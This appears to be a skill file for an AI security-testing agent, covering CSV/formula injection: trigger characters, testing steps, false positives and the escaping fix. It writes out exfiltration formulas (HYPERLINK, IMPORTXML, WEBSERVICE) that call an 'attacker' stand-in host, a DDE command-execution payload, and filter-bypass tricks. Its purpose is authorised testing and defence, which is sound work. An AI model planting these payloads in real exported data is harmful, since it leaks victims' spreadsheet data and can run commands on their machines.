---
name: csv_formula_injection
description: CSV/formula injection (CIID) testing for spreadsheet code execution and data exfiltration via exported data
---

# CSV / Formula Injection

CSV (formula) injection, also called CIID (CSV Injection / Improper Data Interpretation), occurs when an application exports user-controlled data into CSV/TSV/XLS(X) files that victims open in spreadsheet software. If a cell value begins with a formula trigger, the spreadsheet executes it, enabling data exfiltration, command execution (via DDE/legacy features), or phishing.

## Attack Surface

**Scope**
- Any feature exporting user-supplied data to CSV/TSV/XLSX (reports, user lists, logs, audit trails, invoices)
- Admin dashboards exporting user-submitted fields (names, addresses, comments, support tickets)
- Second-order: attacker submits data as a low-priv user; an admin later exports and opens it

**Trigger Characters (leading char of a cell)**
- `=`, `+`, `-`, `@`
- Also tab (`\t`) and carriage return (`\r`) followed by a trigger
- Spreadsheet evaluates these as formulas on open

## Key Vulnerabilities

### Formula Execution & Exfiltration

- `=HYPERLINK("http://attacker/?d="&A1,"click")` exfiltrates a neighboring cell when clicked
- `=IMPORTXML("http://attacker/?"&A1, "//a")` (Google Sheets) auto-fetches on open
- `=WEBSERVICE("http://attacker/?leak="&A1)` (older Excel) for automatic exfiltration
- `=cmd|'/c calc'!A1` legacy Excel DDE → command execution (often prompts; still impactful)

### Phishing / Content Spoofing

- Crafted hyperlinks and labels that mislead the victim into visiting attacker sites
- Fake "error" formulas instructing the user to take actions

### Second-Order Delivery

- Low-privilege user injects payload into a field (e.g., profile name)
- Privileged user exports the dataset; payload triggers in their trusted context

## Bypass Techniques

- Leading whitespace stripping: some apps strip the first space but leave the formula (`" =cmd"` → `=cmd`)
- Encoding/round-tripping: payload survives sanitization that only filters HTML/script, not spreadsheet triggers
- Field concatenation: payload spread across fields recombined in the export
- Delimiter abuse: inject extra commas/quotes to create new cells containing formulas

## Testing Methodology

1. **Find exports** - Identify every CSV/TSV/XLSX export and which fields it includes
2. **Map inputs** - Determine which user-controlled fields land in exported cells
3. **Inject triggers** - Submit values starting with `=`, `+`, `-`, `@` (and `\t`/`\r` variants)
4. **Export & inspect** - Download the file; confirm the cell retains the raw formula (no escaping)
5. **Open safely** - In an isolated, controlled spreadsheet, verify it is interpreted as a formula
6. **Exfil proof** - Use a HYPERLINK/IMPORTXML/WEBSERVICE payload to an OAST endpoint
7. **Second-order** - Verify low-priv input reaches a high-priv export

## Validation

1. Show the exported cell begins with a trigger char and is stored unescaped
2. Demonstrate the spreadsheet interpreting it as a formula (controlled environment)
3. For exfiltration, show an OAST callback or visible data leak on open/click
4. Document the input field, export feature, and exact payload

## False Positives

- Exports that prefix risky cells with `'` (apostrophe) or a space, neutralizing formulas
- Values wrapped/escaped so the spreadsheet treats them as text
- Fields that never reach an export, or exports of system-only data
- Non-spreadsheet consumers (pure data pipelines) that never evaluate formulas
- Modern Excel blocking DDE/WEBSERVICE by default (note reduced impact, still report HYPERLINK/IMPORTXML)

## Impact

- Data exfiltration from the victim's spreadsheet (often an admin's privileged view)
- Command execution via DDE on legacy/misconfigured Excel
- Phishing and content spoofing within trusted internal reports

## Pro Tips

1. Prefix risky cells with `'` or escape leading `=+-@` on export — the standard fix to recommend
2. HYPERLINK and IMPORTXML are the most reliable, low-prompt exfiltration vectors
3. Test second-order paths: low-priv submission → admin export is high impact
4. Watch for partial sanitization (stripping one leading space) that still leaves a formula
5. Validate in an isolated environment; never run untrusted formulas on a real workstation
6. Tab/CR-prefixed payloads can sneak past naive first-char checks
7. Note the spreadsheet/version since DDE behavior varies by Excel security settings

## Summary

Exported data that starts with a formula trigger turns the recipient's spreadsheet into an execution and exfiltration surface, especially when an admin opens user-submitted content. Escape leading formula characters on export and treat all exported user data as untrusted.
